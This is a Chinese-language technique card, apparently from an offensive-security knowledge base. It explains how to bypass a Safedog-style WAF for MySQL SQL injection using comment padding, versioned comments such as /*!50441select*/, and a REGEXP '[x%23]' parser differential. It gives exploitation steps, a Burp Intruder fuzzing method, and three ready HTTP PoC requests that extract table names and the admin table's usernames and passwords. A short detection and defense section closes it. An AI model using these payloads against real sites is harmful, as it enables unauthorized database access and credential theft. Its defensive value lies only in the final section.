---
id: web-generic-sqli-safedog-comment-parser-differential-regexp
title: 安全狗类 WAF 注释解析差异绕过：注释填充 fuzz 拆 order by/union select + REGEXP 字符类藏 %23 让 WAF 把后续 payload 当注释
type: scenario
domain: web
path: web/generic/sqli
technique: safedog-comment-parser-differential-regexp-bypass
aliases:
- 安全狗 SQL 注入绕过
- REGEXP 字符类绕过 WAF
- '%23 注释解析差异'
- 注释 fuzz 绕过 order by
- /*!50441select*/ 绕过
- Burp Intruder 注释爆破
tags:
- sqli
- waf-bypass
- safedog
- comment
- regexp
- parser-differential
- mysql
- burp-intruder
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V716
  verified_at: '2026-11-14T01:52:45+08:00'
  notes: 已对照原文及图 21-31 核对注释填充 fuzz（/*%!* 2-4、250 拦截/271 放行）与 /*!50441select*/ union 读出 school/root@localhost 及 admin 数据；REGEXP 变体原文无截图，卡内已如实标 medium；未本机复跑。
---

## 一句话结论

对按正则/字符串匹配关键字的 WAF（文中为安全狗），有两种互补的注释技巧：① 用 Burp Intruder 对 `/*%!*` 字符集 fuzz 出「能插进 `order`/`by`、`union`/`select` 之间且仍被 MySQL 当空白」的注释组合，再用 `/*!50441select*/` 版本注释把关键字藏进注释；② 更关键的解析差异——`id=1 REGEXP "[x%23]"` 经 URL 解码后 `#` 落在 MySQL 正则字符类里（MySQL 不当注释），而 WAF 看到 `#` 就把后面整段当作注释丢弃，于是可以紧跟 `union/*...*/select/*...*/` 在 WAF 视野之外完成注入。

## 原理

- **两种解析器对注释的理解不同**：WAF 通常在 URL 解码后的字符串层面找 `#`/`--` 并截断（认为后面是注释），不理解 SQL 的引号与正则字面量；MySQL 词法分析知道 `#` 只有出现在字符串/标识符之外才是注释。把 `#`（URL 编码 `%23`）放进双引号内的正则字符类 `"[x#]"`，MySQL 把它当正则的一个普通字符，WAF 却当作行注释起点。这是 parser differential，不是编码技巧。
- **REGEXP 为什么不影响利用**：`id=1 REGEXP "[x#]"` 的布尔结果通常为假，但原查询为空集并不妨碍后面的 `UNION SELECT` 单独返回注入结果；关键是整条 SQL 语法合法且 WAF 只检查了 `id=1 REGEXP "[x` 这一小段。
- **注释当空白**：MySQL 把 `/**/` 视为 token 分隔（等价空白）。若 WAF 规则是 `order\s+by`、`union\s+select` 这类正则，在关键字之间插入注释即可破坏匹配；`/*!50441select*/` 是 MySQL 可执行注释（服务器版本 ≥ 5.4.41 时执行内部 `select`），而 WAF 把 `/*!...*/` 整体当注释，看不到 `select`。
- **fuzz 是工程方法而非固定 payload**：不同 WAF 版本对注释字符的过滤不同，文中用 Burp Intruder 在两个关键字之间放 payload 位置，payload 类型 Brute forcer，字符集 `/*%!*`、长度 2-4，比较响应长度（文中拦截为 250、放行为 271）定位可用组合，例如 `/**/`、`/*%2a%2a*/`、`/*//////*/`。
- **函数名同样可用注释隔开**：`database(/*///*/)`、`user(/*///*/)` 让 `database\(` 这类正则失配，MySQL 视注释为空白正常解析。
- **and 被拦时的替代**：`if((1=1),1,2)` 不含 `and`，在 WHERE 中直接作为布尔表达式使用，绕过针对 `and 1=1`/`and 'a'>1` 的规则。
- **边界**：该技巧依赖 WAF 的注释处理实现；换成基于词法分析/语法树的 WAF 或云 WAF 的语义引擎会失效。`/*!NNNNN` 的版本号需 ≤ 目标 MySQL 版本。

## 触发条件

- 目标部署的是按字符串/正则匹配 SQL 关键字、且对 `#`/`--` 做粗暴注释截断的 WAF（文中为安全狗）。
- 后端为 MySQL（版本注释与 `#` 注释语义成立），存在字符串/数字上下文注入点。
- 注入结果能通过 UNION 回显、报错或页面差异被观察到。
- 攻击者能对 WAF 做差异 fuzz（Burp Intruder/自写脚本）以校准注释组合。

## 利用步骤

1. 探测拦截边界：`and 1=1`、`and 'a'>1`、`and -1>1`、`and -1<>1` 均被拦，而 `if((1=1),1,2)` 放行 → 后续用 `if()` 代替 `and`。
2. 绕过 `order by`：`id=1/**/order/*//////*/by 3`（或 fuzz 出的其他注释组合）。
3. 绕过 `union select`：`id=1/**/union/*//////*//*!50441select*/ 1,2,3`；确认回显列后取库名/用户：`... 1,database(/*///*/),user(/*///*/)`。
4. fuzz 校准（可选）：Burp Intruder 在两个关键字间爆破 `/*%!*` 的 2-4 位组合，按响应长度/状态筛出放行 payload。
5. 用 REGEXP 解析差异把后半段藏出 WAF 视野：
   `id=1 REGEXP "[x%23]" /****/union/*//*//*!50441select*//*//*/1,2,group_concat(table_name) from information_schema.tables where table_schema=database(/*//*/)`
   之后同法换 `column_name`、再 `group_concat(password),group_concat(username) from admin` 取数据。
6. 若 `#` 被双重编码/过滤，尝试 `%2523`、换 `-- ` 注释、或改在 `"..."` 字符串字面量中藏注释符。

## PoC

```http
GET /index.php?id=1/**/order/*//////*/by%203 HTTP/1.1
```

```http
GET /index.php?id=1/**/union/*//////*//*!50441select*/%201,database(/*///*/),user(/*///*/) HTTP/1.1
```

```http
GET /index.php?id=1%20REGEXP%20%22[x%23]%22%20/****/union/*//*//*!50441select*//*//*/1,2,group_concat(table_name)%20from%20information_schema.tables%20where%20table_schema=database(/*//*/) HTTP/1.1
```

说明：前两条 bypass（注释填充 + 版本注释）在文中截图里成功读出 `school`/`root@localhost`、表名与 `admin` 表数据；REGEXP 变体原文只给出 payload 形态（`REGEXP "[…任意%23]"`，字符类内藏 `#`）与文字说明，未附该变体截图（本卡 PoC 以 `[x%23]` 具体化），故本卡 confidence 定为 medium，实际使用前需自行校准。

## 变体与关联

- [[web-generic-sqli-ai-waf-mysql-versioned-comment-bypass]]：同样利用 `/*!NNNNN...*/` 可执行注释，但对面是 AI/语义 WAF，靠「WAF 把版本注释整体当注释」；本卡的 REGEXP `%23` 是另一类注释解析差异，且针对安全狗的正则字符串匹配。
- [[web-generic-sqli-360webscan-whitelist-url-bypass]]：360 防护的白名单 URL 绕过；同属国产 WAF 绕过，但触发面不同。
- [[web-generic-sqli-keyword-double-write-bypass]]、[[web-generic-sqli-waf-newline-keyword-split-hex]]：关键字拆分类绕过；本卡是注释拆分 + 注释语义差异。
- 变体：注释组合可换 `/**/`、`/*%2a%2a*/`、`/*//////*/`；版本号按目标 MySQL 调整（`/*!50000select*/`/`/*!80000select*/`）；也可把 `from`、`where` 分别包进版本注释。
- 边界：基于 AST/词法分析的 WAF、云 WAF 语义引擎、或对 `REGEXP` 内联字符串做专门解析的实现会挡住；`#` 需在 MySQL 侧处于字符串/正则字面量内才不被当注释。

## 检测与防御

- 检测：请求中出现 `REGEXP "..."` 且字符串内含 `#`/`%23`、`/*!` 版本注释、关键字之间的异常注释填充、`database(/*...*/)` 等函数内注释。
- 检测：同一参数短时间多次变化注释组合（fuzz 特征）；响应长度/状态码出现两类稳定分布。
- 防御：WAF 升级为 SQL 词法/语法分析（先解析再匹配），不要用字符串层面截断注释；对接入流量做递归 URL 解码与规范化后再检测；对 `REGEXP`/`RLIKE` 字面量内的注释符单独建模。
- 防御（应用侧）：参数化查询从根源消除注入面；最小化数据库权限；统一错误页避免回显差异。
- 响应：还原被截断 payload 的完整原文（日志需记录 URL 解码前/后两份），排查同一来源的 UNION 数据读取与 `admin` 表访问。
